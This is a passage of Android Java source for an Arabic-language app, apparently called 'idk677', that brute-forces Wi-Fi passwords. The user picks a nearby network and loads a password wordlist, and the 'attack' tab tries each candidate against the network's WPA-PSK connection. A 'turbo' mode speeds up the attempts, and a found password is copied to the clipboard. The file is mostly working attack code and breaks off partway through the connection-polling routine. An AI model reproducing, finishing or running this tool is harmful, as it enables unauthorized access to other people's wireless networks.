package com.tyz.wifichk;

import android.Manifest;
import android.content.BroadcastReceiver;
import android.content.ClipboardManager;
import android.content.ClipData;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.ConnectivityManager;
import android.net.Network;
import android.net.NetworkCapabilities;
import android.net.NetworkInfo;
import android.net.NetworkRequest;
import android.net.Uri;
import android.net.wifi.ScanResult;
import android.net.wifi.SupplicantState;
import android.net.wifi.WifiConfiguration;
import android.net.wifi.WifiManager;
import android.net.wifi.WifiNetworkSpecifier;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.os.VibrationEffect;
import android.os.Vibrator;
import android.provider.OpenableColumns;
import android.text.Editable;
import android.text.TextUtils;
import android.text.TextWatcher;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.EditText;
import android.widget.FrameLayout;
import android.widget.LinearLayout;
import android.widget.RelativeLayout;
import android.widget.ProgressBar;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.util.ArrayList;
import java.util.Collections;
import java.util.LinkedHashSet;
import java.util.List;

public class MainActivity extends android.app.Activity {

    private static final int PERM_REQ = 100;
    private static final int FILE_PICK = 200;

    // ─── PALETTE ───────────────────────────────────────────────
    private static final int BG        = 0xFF0A0A0C;
    private static final int SURFACE   = 0xFF141416;
    private static final int CARD      = 0xFF1C1C1E;
    private static final int CARD_ALT  = 0xFF222224;
    private static final int DIVIDER   = 0xFF2C2C2E;
    private static final int TXT       = 0xFFE5E5EA;
    private static final int TXT_DIM   = 0xFF8E8E93;
    private static final int TXT_DARK  = 0xFF636366;
    private static final int ACCENT    = 0xFF0A84FF;
    private static final int GREEN     = 0xFF30D158;
    private static final int RED       = 0xFFFF453A;
    private static final int ORANGE    = 0xFFFF9F0A;
    private static final int CYAN      = 0xFF64D2FF;
    private static final int PURPLE    = 0xFFBF5AF2;

    private WifiManager wifiManager;
    private ConnectivityManager connManager;
    private Handler handler = new Handler(Looper.getMainLooper());

    // tabs
    private static final int TAB_SCAN = 0, TAB_EDITOR = 1, TAB_ATTACK = 2;
    private int currentTab = TAB_SCAN;

    // pages
    private View scanPage, editorPage, attackPage;

    // scan — cards go directly into scanContent
    private LinearLayout scanContent;
    private int networkCardStartIndex;
    private TextView scanStatus;

    // editor
    private EditText editorField;
    private TextView lineCountLabel;

    // attack
    private TextView targetLabel, timerLabel, speedLabel, progressText, ppsLabel;
    private ProgressBar progressBar;
    private LinearLayout passwordListLayout;
    private ScrollView passwordScroll;
    private TextView startBtnLabel;
    private View resultBanner;
    private TextView resultText, resultPass;

    // nav
    private TextView navScanLabel, navEditorLabel, navAttackLabel;
    private View navScanDot, navEditorDot, navAttackDot;

    // state
    private String selectedSSID = null;
    private String selectedBSSID = null;
    private String originalSSID = null;
    private List<String> wordlist = new ArrayList<>();
    private List<TextView> statusLabels = new ArrayList<>();

    private ConnectivityManager.NetworkCallback activeCallback = null;
    private volatile boolean running = false;
    private volatile boolean stopRequested = false;
    private boolean legacyBlocked = false;
    private long startTime = 0;
    private int currentIndex = 0;
    private List<String> foundPasswords = new ArrayList<>();

    // speed: 0=normal, 1=fast, 2=turbo
    private int speedMode = 2;
    private static final int[] POLL_MS_MODES   = {400, 250, 150};
    private static final int[] MAX_POLLS_MODES = {10,  7,   5};
    private static final String[] SPEED_NAMES  = {"عادي", "سريع", "خارق"};
    private static final int[] SPEED_COLORS    = {ACCENT, ORANGE, RED};

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        wifiManager = (WifiManager) getApplicationContext().getSystemService(WIFI_SERVICE);
        connManager = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);

        if (Build.VERSION.SDK_INT >= 21) {
            getWindow().setStatusBarColor(BG);
            getWindow().setNavigationBarColor(SURFACE);
        }

        // save original network
        try {
            android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
            if (wi != null && wi.getSSID() != null) {
                originalSSID = wi.getSSID().replace("\"", "");
                if ("<unknown ssid>".equals(originalSSID)) originalSSID = null;
            }
        } catch (Exception ignored) {}

        try {
            setContentView(buildUI());
            requestPerms();
        } catch (Exception e) {
            TextView err = new TextView(this);
            err.setText("Error: " + e.getMessage());
            err.setTextColor(0xFFFF453A);
            err.setPadding(40, 200, 40, 40);
            err.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
            setContentView(err);
        }
    }

    private void requestPerms() {
        List<String> p = new ArrayList<>();
        p.add(Manifest.permission.ACCESS_FINE_LOCATION);
        p.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        if (Build.VERSION.SDK_INT >= 33) p.add(Manifest.permission.NEARBY_WIFI_DEVICES);
        boolean need = false;
        for (String s : p) if (checkSelfPermission(s) != PackageManager.PERMISSION_GRANTED) { need = true; break; }
        if (need) requestPermissions(p.toArray(new String[0]), PERM_REQ);
        else startScan();
    }

    @Override
    public void onRequestPermissionsResult(int r, String[] p, int[] g) {
        if (r == PERM_REQ) startScan();
    }

    // ═══════════════════════════════════════════════════════════
    //  ROOT UI — RelativeLayout: pages fill above, nav at bottom
    // ═══════════════════════════════════════════════════════════

    private View buildUI() {
        RelativeLayout root = new RelativeLayout(this);
        root.setBackgroundColor(BG);

        // build all pages first
        scanPage = buildScanPage();
        editorPage = buildEditorPage();
        attackPage = buildAttackPage();

        // bottom nav
        LinearLayout nav = buildBottomNav();
        int navId = View.generateViewId();
        nav.setId(navId);
        RelativeLayout.LayoutParams navLp = new RelativeLayout.LayoutParams(match(), wrap());
        navLp.addRule(RelativeLayout.ALIGN_PARENT_BOTTOM);
        root.addView(nav, navLp);

        // pages container above nav
        FrameLayout pages = new FrameLayout(this);
        pages.addView(scanPage, frameFill());
        pages.addView(editorPage, frameFill());
        pages.addView(attackPage, frameFill());

        RelativeLayout.LayoutParams pagesLp = new RelativeLayout.LayoutParams(match(), match());
        pagesLp.addRule(RelativeLayout.ABOVE, navId);
        root.addView(pages, pagesLp);

        // initial visibility
        editorPage.setVisibility(View.GONE);
        attackPage.setVisibility(View.GONE);

        return root;
    }

    // ═══════════════════════════════════════════════════════════
    //  SCAN PAGE — ScrollView > LinearLayout, cards added directly
    // ═══════════════════════════════════════════════════════════

    private View buildScanPage() {
        ScrollView scroll = new ScrollView(this);
        scroll.setBackgroundColor(BG);
        scroll.setFillViewport(true);

        scanContent = vStack();

        // header
        LinearLayout hdr = hStack();
        hdr.setPadding(dp(20), dp(48), dp(20), dp(14));
        hdr.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = label("idk677", 22, TXT, true);
        title.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        hdr.addView(title, new LinearLayout.LayoutParams(0, wrap(), 1f));

        TextView refreshBtn = chipBtn("تحديث", ACCENT, 0x200A84FF);
        refreshBtn.setOnClickListener(v -> startScan());
        hdr.addView(refreshBtn);

        scanContent.addView(hdr, matchWrap());

        // status
        scanStatus = label("جاري البحث...", 12, TXT_DIM, false);
        scanStatus.setPadding(dp(20), 0, dp(20), dp(6));
        scanContent.addView(scanStatus, matchWrap());

        // divider
        View div = new View(this);
        div.setBackgroundColor(DIVIDER);
        LinearLayout.LayoutParams divLp = matchWrap();
        divLp.height = dp(1);
        scanContent.addView(div, divLp);

        // mark where network cards start — everything after this index is a card
        networkCardStartIndex = scanContent.getChildCount();

        scroll.addView(scanContent, new ScrollView.LayoutParams(match(), wrap()));
        return scroll;
    }

    // ═══════════════════════════════════════════════════════════
    //  EDITOR PAGE
    // ═══════════════════════════════════════════════════════════

    private View buildEditorPage() {
        RelativeLayout rel = new RelativeLayout(this);
        rel.setBackgroundColor(BG);

        // top: header + line count + divider
        LinearLayout topArea = vStack();
        int topId = View.generateViewId();
        topArea.setId(topId);

        LinearLayout hdr = hStack();
        hdr.setPadding(dp(20), dp(48), dp(20), dp(10));
        hdr.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = label("كلمات المرور", 20, TXT, true);
        hdr.addView(title, new LinearLayout.LayoutParams(0, wrap(), 1f));

        LinearLayout btns = hStack();
        btns.setGravity(Gravity.CENTER_VERTICAL);

        TextView fileBtn = chipBtn("ملف", ACCENT, 0x200A84FF);
        fileBtn.setOnClickListener(v -> pickFile());
        btns.addView(fileBtn);

        TextView pasteBtn = chipBtn("لصق", CYAN, 0x2064D2FF);
        LinearLayout.LayoutParams pbLp = wrapWrap(); pbLp.leftMargin = dp(6);
        pasteBtn.setOnClickListener(v -> pasteFromClipboard());
        btns.addView(pasteBtn, pbLp);

        TextView clearBtn = chipBtn("حذف", RED, 0x20FF453A);
        LinearLayout.LayoutParams cbLp = wrapWrap(); cbLp.leftMargin = dp(6);
        clearBtn.setOnClickListener(v -> { editorField.setText(""); updateLineCount(); });
        btns.addView(clearBtn, cbLp);

        hdr.addView(btns);
        topArea.addView(hdr, matchWrap());

        lineCountLabel = label("0 سطر", 12, TXT_DIM, true);
        lineCountLabel.setPadding(dp(20), 0, dp(20), dp(6));
        lineCountLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        topArea.addView(lineCountLabel, matchWrap());

        View div = new View(this);
        div.setBackgroundColor(DIVIDER);
        LinearLayout.LayoutParams divLp = matchWrap(); divLp.height = dp(1);
        topArea.addView(div, divLp);

        RelativeLayout.LayoutParams topLp = new RelativeLayout.LayoutParams(match(), wrap());
        topLp.addRule(RelativeLayout.ALIGN_PARENT_TOP);
        rel.addView(topArea, topLp);

        // bottom: action bar
        LinearLayout actionBar = hStack();
        int botId = View.generateViewId();
        actionBar.setId(botId);
        actionBar.setBackgroundColor(SURFACE);
        actionBar.setPadding(dp(16), dp(10), dp(16), dp(10));
        actionBar.setGravity(Gravity.CENTER_VERTICAL);

        TextView readyLabel = label("جاهز للفحص", 14, TXT_DIM, false);
        actionBar.addView(readyLabel, new LinearLayout.LayoutParams(0, wrap(), 1f));

        TextView goBtn = label("فحص", 15, 0xFF000000, true);
        goBtn.setGravity(Gravity.CENTER);
        goBtn.setPadding(dp(28), dp(10), dp(28), dp(10));
        goBtn.setBackground(pill(GREEN, dp(20)));
        goBtn.setOnClickListener(v -> {
            loadEditorToWordlist();
            if (wordlist.isEmpty()) {
                Toast.makeText(this, "لا توجد كلمات مرور", Toast.LENGTH_SHORT).show();
                return;
            }
            if (selectedSSID == null) {
                Toast.makeText(this, "اختر شبكة أولا", Toast.LENGTH_SHORT).show();
                switchTab(TAB_SCAN);
                return;
            }
            switchTab(TAB_ATTACK);
            buildPasswordList();
        });
        actionBar.addView(goBtn);

        RelativeLayout.LayoutParams botLp = new RelativeLayout.LayoutParams(match(), wrap());
        botLp.addRule(RelativeLayout.ALIGN_PARENT_BOTTOM);
        rel.addView(actionBar, botLp);

        // middle: editor scroll
        editorField = new EditText(this);
        editorField.setBackgroundColor(0x00000000);
        editorField.setTextColor(TXT);
        editorField.setTextSize(TypedValue.COMPLEX_UNIT_SP, 14);
        editorField.setTypeface(Typeface.MONOSPACE);
        editorField.setHint("اكتب كل كلمة مرور في سطر...\n\nأو اضغط \"ملف\" لتحميل قائمة\nأو \"لصق\" للصق من الحافظة");
        editorField.setHintTextColor(TXT_DARK);
        editorField.setGravity(Gravity.TOP | Gravity.RIGHT);
        editorField.setPadding(dp(16), dp(12), dp(16), dp(12));
        editorField.setMinLines(10);
        editorField.setInputType(android.text.InputType.TYPE_CLASS_TEXT
                | android.text.InputType.TYPE_TEXT_FLAG_MULTI_LINE
                | android.text.InputType.TYPE_TEXT_FLAG_NO_SUGGESTIONS);
        editorField.setVerticalScrollBarEnabled(true);
        editorField.addTextChangedListener(new TextWatcher() {
            public void beforeTextChanged(CharSequence s, int a, int b, int c) {}
            public void onTextChanged(CharSequence s, int a, int b, int c) {}
            public void afterTextChanged(Editable e) { updateLineCount(); }
        });

        ScrollView edScroll = new ScrollView(this);
        edScroll.addView(editorField, new ScrollView.LayoutParams(match(), wrap()));

        RelativeLayout.LayoutParams midLp = new RelativeLayout.LayoutParams(match(), 0);
        midLp.addRule(RelativeLayout.BELOW, topId);
        midLp.addRule(RelativeLayout.ABOVE, botId);
        rel.addView(edScroll, midLp);

        return rel;
    }

    private void updateLineCount() {
        String text = editorField.getText().toString().trim();
        if (text.isEmpty()) {
            lineCountLabel.setText("0 سطر");
            lineCountLabel.setTextColor(TXT_DIM);
            return;
        }
        int count = 0;
        for (String line : text.split("\\n")) {
            if (!line.trim().isEmpty()) count++;
        }
        lineCountLabel.setText(count + " سطر");
        lineCountLabel.setTextColor(count > 0 ? ACCENT : TXT_DIM);
    }

    private void pasteFromClipboard() {
        ClipboardManager clip = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
        if (clip == null || !clip.hasPrimaryClip()) {
            Toast.makeText(this, "الحافظة فارغة", Toast.LENGTH_SHORT).show();
            return;
        }
        ClipData cd = clip.getPrimaryClip();
        if (cd == null || cd.getItemCount() == 0) return;
        CharSequence text = cd.getItemAt(0).getText();
        if (text == null || text.length() == 0) {
            Toast.makeText(this, "الحافظة فارغة", Toast.LENGTH_SHORT).show();
            return;
        }
        String current = editorField.getText().toString();
        if (!current.trim().isEmpty() && !current.endsWith("\n")) current += "\n";
        editorField.setText(current + text.toString());
        editorField.setSelection(editorField.getText().length());
        updateLineCount();
        Toast.makeText(this, "تم اللصق", Toast.LENGTH_SHORT).show();
    }

    private void loadEditorToWordlist() {
        wordlist.clear();
        String text = editorField.getText().toString();
        LinkedHashSet<String> unique = new LinkedHashSet<>();
        for (String line : text.split("\\n")) {
            line = line.trim();
            if (!line.isEmpty()) unique.add(line);
        }
        wordlist.addAll(unique);
    }

    // ═══════════════════════════════════════════════════════════
    //  ATTACK PAGE
    // ═══════════════════════════════════════════════════════════

    private View buildAttackPage() {
        RelativeLayout rel = new RelativeLayout(this);
        rel.setBackgroundColor(BG);

        // top area
        LinearLayout topArea = vStack();
        int topId = View.generateViewId();
        topArea.setId(topId);

        LinearLayout hdr = hStack();
        hdr.setPadding(dp(20), dp(48), dp(20), dp(10));
        hdr.setGravity(Gravity.CENTER_VERTICAL);

        TextView title = label("الفحص", 20, TXT, true);
        hdr.addView(title, new LinearLayout.LayoutParams(0, wrap(), 1f));

        startBtnLabel = label("ابدأ", 15, 0xFF000000, true);
        startBtnLabel.setGravity(Gravity.CENTER);
        startBtnLabel.setPadding(dp(28), dp(10), dp(28), dp(10));
        startBtnLabel.setBackground(pill(GREEN, dp(20)));
        startBtnLabel.setOnClickListener(v -> onStartStop());
        hdr.addView(startBtnLabel);

        topArea.addView(hdr, matchWrap());

        // target card
        LinearLayout targetCard = hStack();
        targetCard.setBackground(roundRect(CARD, dp(12)));
        targetCard.setPadding(dp(14), dp(12), dp(14), dp(12));
        targetCard.setGravity(Gravity.CENTER_VERTICAL);
        LinearLayout.LayoutParams tcLp = matchWrap();
        tcLp.leftMargin = dp(16); tcLp.rightMargin = dp(16);
        topArea.addView(targetCard, tcLp);

        TextView wifiIcon = label("((.))", 13, ACCENT, true);
        wifiIcon.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams wiLp = wrapWrap(); wiLp.rightMargin = dp(10);
        targetCard.addView(wifiIcon, wiLp);

        LinearLayout targetCol = vStack();
        TextView targetHint = label("الهدف", 10, TXT_DIM, true);
        targetCol.addView(targetHint, matchWrap());
        targetLabel = label("اختر شبكة", 16, TXT, true);
        targetCol.addView(targetLabel, matchWrap());
        targetCard.addView(targetCol, new LinearLayout.LayoutParams(0, wrap(), 1f));

        TextView changeBtn = chipBtn("تغيير", TXT_DIM, 0x15FFFFFF);
        changeBtn.setOnClickListener(v -> { if (!running) switchTab(TAB_SCAN); });
        targetCard.addView(changeBtn);

        // speed selector
        LinearLayout speedRow = hStack();
        speedRow.setGravity(Gravity.CENTER_VERTICAL);
        speedRow.setPadding(dp(16), dp(12), dp(16), dp(4));

        TextView speedTitle = label("السرعة:", 13, TXT_DIM, true);
        speedRow.addView(speedTitle, wrapWrap());

        for (int i = 0; i < 3; i++) {
            final int mode = i;
            TextView btn = label(SPEED_NAMES[i], 12, mode == speedMode ? 0xFF000000 : SPEED_COLORS[i], true);
            btn.setPadding(dp(14), dp(6), dp(14), dp(6));
            btn.setBackground(pill(mode == speedMode ? SPEED_COLORS[i] : (SPEED_COLORS[i] & 0x20FFFFFF), dp(12)));
            btn.setGravity(Gravity.CENTER);
            LinearLayout.LayoutParams bLp = wrapWrap(); bLp.leftMargin = dp(6);
            btn.setOnClickListener(v -> { if (!running) { speedMode = mode; rebuildSpeedRow(speedRow); } });
            btn.setTag("speed_" + i);
            speedRow.addView(btn, bLp);
        }

        View spacer = new View(this);
        speedRow.addView(spacer, new LinearLayout.LayoutParams(0, 1, 1f));

        speedLabel = label(SPEED_NAMES[speedMode], 12, SPEED_COLORS[speedMode], true);
        speedLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        speedRow.addView(speedLabel);

        topArea.addView(speedRow, matchWrap());

        // stats
        LinearLayout statRow = hStack();
        statRow.setPadding(dp(16), dp(8), dp(16), dp(4));
        statRow.setGravity(Gravity.CENTER_VERTICAL);

        timerLabel = label("0.0s", 13, TXT_DIM, true);
        timerLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        statRow.addView(timerLabel);

        ppsLabel = label("", 11, PURPLE, true);
        ppsLabel.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        LinearLayout.LayoutParams ppsLp = wrapWrap(); ppsLp.leftMargin = dp(10);
        statRow.addView(ppsLabel, ppsLp);

        View sp2 = new View(this);
        statRow.addView(sp2, new LinearLayout.LayoutParams(0, 1, 1f));

        progressText = label("0/0", 13, TXT_DIM, true);
        progressText.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        statRow.addView(progressText);

        topArea.addView(statRow, matchWrap());

        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        LinearLayout.LayoutParams pbLp2 = matchWrap();
        pbLp2.height = dp(2); pbLp2.leftMargin = dp(16); pbLp2.rightMargin = dp(16); pbLp2.topMargin = dp(4);
        topArea.addView(progressBar, pbLp2);

        // result banner
        LinearLayout bannerWrap = vStack();
        bannerWrap.setPadding(dp(16), dp(8), dp(16), dp(4));

        LinearLayout bannerCard = vStack();
        bannerCard.setBackground(roundRect(GREEN, dp(12)));
        bannerCard.setPadding(dp(16), dp(12), dp(16), dp(12));
        bannerCard.setGravity(Gravity.CENTER);

        resultText = label("", 14, 0xFF000000, true);
        resultText.setGravity(Gravity.CENTER);
        bannerCard.addView(resultText, matchWrap());

        resultPass = label("", 18, 0xFF000000, true);
        resultPass.setGravity(Gravity.CENTER);
        resultPass.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
        resultPass.setOnClickListener(v -> {
            String pw = resultPass.getText().toString().trim();
            if (!pw.isEmpty()) {
                ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                if (cm != null) { cm.setPrimaryClip(ClipData.newPlainText("pw", pw)); Toast.makeText(this, "تم النسخ", Toast.LENGTH_SHORT).show(); }
            }
        });
        LinearLayout.LayoutParams rpLp = matchWrap(); rpLp.topMargin = dp(2);
        bannerCard.addView(resultPass, rpLp);

        bannerWrap.addView(bannerCard, matchWrap());
        resultBanner = bannerWrap;
        topArea.addView(resultBanner, matchWrap());
        resultBanner.setVisibility(View.GONE);

        RelativeLayout.LayoutParams topLp = new RelativeLayout.LayoutParams(match(), wrap());
        topLp.addRule(RelativeLayout.ALIGN_PARENT_TOP);
        rel.addView(topArea, topLp);

        // password scroll
        passwordScroll = new ScrollView(this);
        passwordScroll.setClipToPadding(false);
        passwordListLayout = vStack();
        passwordListLayout.setPadding(dp(4), dp(4), dp(4), dp(80));
        passwordScroll.addView(passwordListLayout);

        RelativeLayout.LayoutParams scrollLp = new RelativeLayout.LayoutParams(match(), 0);
        scrollLp.addRule(RelativeLayout.BELOW, topId);
        scrollLp.addRule(RelativeLayout.ALIGN_PARENT_BOTTOM);
        rel.addView(passwordScroll, scrollLp);

        return rel;
    }

    private void rebuildSpeedRow(LinearLayout speedRow) {
        for (int i = 0; i < 3; i++) {
            View btn = speedRow.findViewWithTag("speed_" + i);
            if (btn instanceof TextView) {
                TextView tb = (TextView) btn;
                tb.setTextColor(i == speedMode ? 0xFF000000 : SPEED_COLORS[i]);
                tb.setBackground(pill(i == speedMode ? SPEED_COLORS[i] : (SPEED_COLORS[i] & 0x20FFFFFF), dp(12)));
            }
        }
        speedLabel.setText(SPEED_NAMES[speedMode]);
        speedLabel.setTextColor(SPEED_COLORS[speedMode]);
    }

    private void buildPasswordList() {
        passwordListLayout.removeAllViews();
        statusLabels.clear();

        for (int i = 0; i < wordlist.size(); i++) {
            LinearLayout row = hStack();
            row.setPadding(dp(10), dp(7), dp(10), dp(7));
            row.setGravity(Gravity.CENTER_VERTICAL);
            if (i % 2 == 0) row.setBackgroundColor(0x06FFFFFF);

            TextView num = label(String.valueOf(i + 1), 11, TXT_DARK, true);
            num.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            num.setGravity(Gravity.CENTER);
            row.addView(num, lp(dp(28), wrap()));

            TextView pass = label(wordlist.get(i), 13, TXT, false);
            pass.setTypeface(Typeface.MONOSPACE);
            pass.setSingleLine(true);
            pass.setEllipsize(TextUtils.TruncateAt.END);
            row.addView(pass, new LinearLayout.LayoutParams(0, wrap(), 1f));

            TextView status = label("·", 11, TXT_DARK, true);
            status.setTypeface(Typeface.MONOSPACE, Typeface.BOLD);
            status.setGravity(Gravity.END);
            row.addView(status, lp(dp(60), wrap()));

            statusLabels.add(status);
            passwordListLayout.addView(row, matchWrap());
        }

        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
        progressText.setText("0/" + wordlist.size());
    }

    // ═══════════════════════════════════════════════════════════
    //  START / STOP
    // ═══════════════════════════════════════════════════════════

    private void onStartStop() {
        if (running) { stopRequested = true; startBtnLabel.setText("..."); return; }

        if (selectedSSID == null) {
            Toast.makeText(this, "اختر شبكة أولا", Toast.LENGTH_SHORT).show();
            switchTab(TAB_SCAN); return;
        }
        if (wordlist.isEmpty()) {
            loadEditorToWordlist();
            if (!wordlist.isEmpty()) buildPasswordList();
        }
        if (wordlist.isEmpty()) {
            Toast.makeText(this, "أدخل كلمات مرور أولا", Toast.LENGTH_SHORT).show();
            switchTab(TAB_EDITOR); return;
        }

        for (TextView tv : statusLabels) { tv.setText("·"); tv.setTextColor(TXT_DARK); }
        resultBanner.setVisibility(View.GONE);

        running = true;
        stopRequested = false;
        legacyBlocked = false;
        currentIndex = 0;
        startTime = System.currentTimeMillis();
        startBtnLabel.setText("إيقاف");
        startBtnLabel.setBackground(pill(RED, dp(20)));
        progressBar.setMax(wordlist.size());
        progressBar.setProgress(0);
        ppsLabel.setText("");

        handler.post(new Runnable() {
            @Override public void run() {
                if (!running) return;
                float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
                timerLabel.setText(String.format("%.1fs", elapsed));
                if (currentIndex > 0 && elapsed > 0) ppsLabel.setText(String.format("%.1f/s", currentIndex / elapsed));
                handler.postDelayed(this, 200);
            }
        });

        runNext();
    }

    private void runNext() {
        if (stopRequested || currentIndex >= wordlist.size()) {
            handler.post(() -> finishCheck(false, null));
            return;
        }

        final int idx = currentIndex;
        final String pass = wordlist.get(idx);

        handler.post(() -> {
            if (idx < statusLabels.size()) {
                statusLabels.get(idx).setText(">>>>");
                statusLabels.get(idx).setTextColor(ORANGE);
            }
            progressBar.setProgress(idx + 1);
            progressText.setText((idx + 1) + "/" + wordlist.size());
            if (idx < passwordListLayout.getChildCount()) {
                View child = passwordListLayout.getChildAt(idx);
                passwordScroll.smoothScrollTo(0, Math.max(0, child.getTop() - dp(60)));
            }
        });

        tryPassword(selectedSSID, pass, success -> {
            handler.post(() -> {
                if (idx < statusLabels.size()) {
                    if (success) {
                        statusLabels.get(idx).setText("FOUND");
                        statusLabels.get(idx).setTextColor(GREEN);
                    } else {
                        statusLabels.get(idx).setText("WRONG");
                        statusLabels.get(idx).setTextColor(0xFF48484A);
                    }
                }
            });
            if (success) {
                handler.post(() -> finishCheck(true, pass));
            } else {
                currentIndex++;
                runNext();
            }
        });
    }

    private void finishCheck(boolean found, String password) {
        running = false;
        float elapsed = (System.currentTimeMillis() - startTime) / 1000f;
        timerLabel.setText(String.format("%.1fs", elapsed));
        startBtnLabel.setText("ابدأ");
        startBtnLabel.setBackground(pill(GREEN, dp(20)));

        if (found && password != null) {
            foundPasswords.add(password);
            resultText.setText("تم العثور على كلمة المرور:");
            resultPass.setText(password);
            resultPass.setVisibility(View.VISIBLE);
            setCardBg(resultBanner, GREEN);
            resultText.setTextColor(0xFF000000);
            resultPass.setTextColor(0xFF000000);
            resultBanner.setVisibility(View.VISIBLE);

            try {
                ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                if (cm != null) cm.setPrimaryClip(ClipData.newPlainText("pw", password));
            } catch (Exception ignored) {}

            try {
                Vibrator vib = (Vibrator) getSystemService(VIBRATOR_SERVICE);
                if (vib != null) {
                    if (Build.VERSION.SDK_INT >= 26) vib.vibrate(VibrationEffect.createOneShot(300, VibrationEffect.DEFAULT_AMPLITUDE));
                    else vib.vibrate(300);
                }
            } catch (Exception ignored) {}

            Toast.makeText(this, "تم نسخ كلمة المرور", Toast.LENGTH_LONG).show();

        } else if (stopRequested) {
            resultText.setText("تم الإيقاف عند " + currentIndex + "/" + wordlist.size());
            resultPass.setVisibility(View.GONE);
            setCardBg(resultBanner, CARD_ALT);
            resultText.setTextColor(TXT);
            resultBanner.setVisibility(View.VISIBLE);
        } else {
            resultText.setText("لم يتم العثور على كلمة المرور");
            resultPass.setVisibility(View.GONE);
            setCardBg(resultBanner, CARD_ALT);
            resultText.setTextColor(TXT);
            resultBanner.setVisibility(View.VISIBLE);
        }
        reconnectOriginal();
    }

    private void setCardBg(View banner, int color) {
        if (banner instanceof ViewGroup && ((ViewGroup) banner).getChildCount() > 0)
            ((ViewGroup) banner).getChildAt(0).setBackground(roundRect(color, dp(12)));
    }

    @SuppressWarnings("deprecation")
    private void reconnectOriginal() {
        if (originalSSID == null) return;
        try {
            List<WifiConfiguration> configs = wifiManager.getConfiguredNetworks();
            if (configs != null) {
                String quoted = "\"" + originalSSID + "\"";
                for (WifiConfiguration c : configs) {
                    if (quoted.equals(c.SSID)) { wifiManager.enableNetwork(c.networkId, true); wifiManager.reconnect(); break; }
                }
            }
        } catch (Exception ignored) {}
    }

    // ═══════════════════════════════════════════════════════════
    //  WIFI ENGINE
    // ═══════════════════════════════════════════════════════════

    private interface PassCB { void onResult(boolean ok); }
    private interface LegacyCB { void onResult(Boolean ok); }

    private void tryPassword(String ssid, String pass, PassCB cb) {
        if (!legacyBlocked) {
            tryLegacyQuiet(ssid, pass, result -> {
                if (result != null) { cb.onResult(result); return; }
                legacyBlocked = true;
                if (Build.VERSION.SDK_INT >= 29) trySpecifier(ssid, pass, cb);
                else cb.onResult(false);
            });
        } else if (Build.VERSION.SDK_INT >= 29) {
            trySpecifier(ssid, pass, cb);
        } else cb.onResult(false);
    }

    @SuppressWarnings("deprecation")
    private void tryLegacyQuiet(String ssid, String pass, LegacyCB cb) {
        try {
            List<WifiConfiguration> existing = wifiManager.getConfiguredNetworks();
            if (existing != null) {
                String quoted = "\"" + ssid + "\"";
                for (WifiConfiguration c : existing) {
                    if (quoted.equals(c.SSID)) wifiManager.removeNetwork(c.networkId);
                }
            }
        } catch (SecurityException ignored) {}

        WifiConfiguration cfg = new WifiConfiguration();
        cfg.SSID = "\"" + ssid + "\"";
        cfg.preSharedKey = "\"" + pass + "\"";
        cfg.allowedKeyManagement.set(WifiConfiguration.KeyMgmt.WPA_PSK);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.RSN);
        cfg.allowedProtocols.set(WifiConfiguration.Protocol.WPA);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.CCMP);
        cfg.allowedPairwiseCiphers.set(WifiConfiguration.PairwiseCipher.TKIP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.CCMP);
        cfg.allowedGroupCiphers.set(WifiConfiguration.GroupCipher.TKIP);

        int id = wifiManager.addNetwork(cfg);
        if (id == -1) { cb.onResult(null); return; }

        wifiManager.disconnect();
        if (!wifiManager.enableNetwork(id, true)) { wifiManager.removeNetwork(id); cb.onResult(null); return; }
        wifiManager.reconnect();

        final int pollMs = POLL_MS_MODES[speedMode];
        final int maxPolls = MAX_POLLS_MODES[speedMode];
        final int netId = id;

        new Thread(() -> {
            boolean connected = false;
            boolean handshakeSeen = false;

            for (int poll = 0; poll < maxPolls; poll++) {
                try { Thread.sleep(pollMs); } catch (InterruptedException e) { break; }
                if (stopRequested) break;

                try {
                    android.net.wifi.WifiInfo wi = wifiManager.getConnectionInfo();
                    if (wi != null) {
                        SupplicantState ss = wi.getSupplicantState();
                        if (ss == SupplicantState.FOUR_WAY_HANDSHAKE || ss == SupplicantState.GROUP_HANDSHAKE
                                || ss == SupplicantState.ASSOCIATING || ss == SupplicantState.ASSOCIATED) {
                            handshakeSeen = true;
                        }
                        if (handshakeSeen && (ss == SupplicantState.DISCONNECTED || ss == SupplicantState.INACTIVE)) break;
                        if (ss == SupplicantState.COMPLETED) {
                            String cur = wi.getSSID() != null ? wi.getSSID().replace("\"", "") : "";
                            if (cur.equals(ssid)) { connected = true; break; }
                        }
                    }
                } catch (Exception ignored) {}

                try {
